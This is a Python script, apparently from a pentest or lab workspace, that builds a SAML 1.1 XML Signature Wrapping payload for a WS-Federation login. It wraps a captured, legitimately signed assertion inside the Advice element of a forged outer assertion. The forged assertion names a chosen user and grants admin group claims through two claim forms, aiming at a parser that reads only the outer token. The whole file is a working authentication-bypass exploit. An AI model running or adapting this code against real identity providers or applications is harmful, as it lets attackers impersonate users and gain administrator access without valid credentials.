#!/usr/bin/env python3
"""Build XSW wresult: evil assertion (root, read first by ReadSamlToken) wrapping the
VERBATIM legit signed assertion inside <Advice> (SAML 1.1-sanctioned nesting).
GetToken() 5.3.0 => token = RST.InnerXml = evil assertion only."""
import re, time, uuid, sys

TD = "/home/kali/.openclaw/workspace/td"
legit = open(f"{TD}/wresult_fresh.xml").read()
m = re.search(r'<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion".*?</ns0:Assertion>', legit, re.S)
assert m, "legit assertion not found"
legit_assertion = m.group(0)
issuer = re.search(r'Issuer="([^"]+)"', legit_assertion).group(1)
audience = re.search(r'<ns0:Audience>([^<]+)</ns0:Audience>', legit_assertion).group(1)

now = int(time.time())
ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now - 120))
noa = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now + 6 * 3600))

SUBJ = ('<ns0:Subject><ns0:NameIdentifier Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">'
        'john.doe@brunnerne.local</ns0:NameIdentifier>'
        '<ns0:SubjectConfirmation><ns0:ConfirmationMethod>urn:oasis:names:tc:SAML:1.0:cm:bearer'
        '</ns0:ConfirmationMethod></ns0:SubjectConfirmation></ns0:Subject>')

evil = (f'<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion" MajorVersion="1" MinorVersion="1" '
        f'AssertionID="_evil{uuid.uuid4().hex}" Issuer="{issuer}" IssueInstant="{ts}">'
        f'<ns0:Conditions NotBefore="{ts}" NotOnOrAfter="{noa}">'
        f'<ns0:AudienceRestrictionCondition><ns0:Audience>{audience}</ns0:Audience>'
        f'</ns0:AudienceRestrictionCondition></ns0:Conditions>'
        f'<ns0:Advice>{legit_assertion}</ns0:Advice>'
        f'<ns0:AuthenticationStatement AuthenticationMethod="urn:oasis:names:tc:SAML:1.0:am:password" '
        f'AuthenticationInstant="{ts}">{SUBJ}</ns0:AuthenticationStatement>'
        f'<ns0:AttributeStatement>{SUBJ}'
        # Form A: same shape as ADFS mock groups claim -> maps to ws-identity/<groups-uri> (IsConfiguredGroupClaim path)
        '<ns0:Attribute AttributeName="http://schemas.microsoft.com/ws/2008/06/identity/claims/groups" '
        'AttributeNamespace="http://schemas.xmlsoap.org/ws/2005/05/identity/claims">'
        '<ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>'
        '<ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue>'
        '</ns0:Attribute>'
        # Form B: maps to exact RoleClaimType (IsInRole path)
        '<ns0:Attribute AttributeName="groups" '
        'AttributeNamespace="http://schemas.microsoft.com/ws/2008/06/identity/claims">'
        '<ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>'
        '<ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue>'
        '</ns0:Attribute>'
        '</ns0:AttributeStatement></ns0:Assertion>')

wresult = ('<ns0:RequestSecurityTokenResponse xmlns:ns0="http://schemas.xmlsoap.org/ws/2005/02/trust">'
           '<ns0:RequestedSecurityToken>' + evil + '</ns0:RequestedSecurityToken>'
           '<ns0:TokenType>urn:oasis:names:tc:SAML:1.0:assertion</ns0:TokenType>'
           f'<ns0:Lifetime><ns0:Created>{ts}</ns0:Created><ns0:Expires>{noa}</ns0:Expires></ns0:Lifetime>'
           '</ns0:RequestSecurityTokenResponse>')

out = sys.argv[1] if len(sys.argv) > 1 else f"{TD}/wresult_evil.xml"
open(out, "w").write(wresult)
print(f"[+] {out}: {len(wresult)} bytes | legit assertion embedded: {legit_assertion[:60]}...")
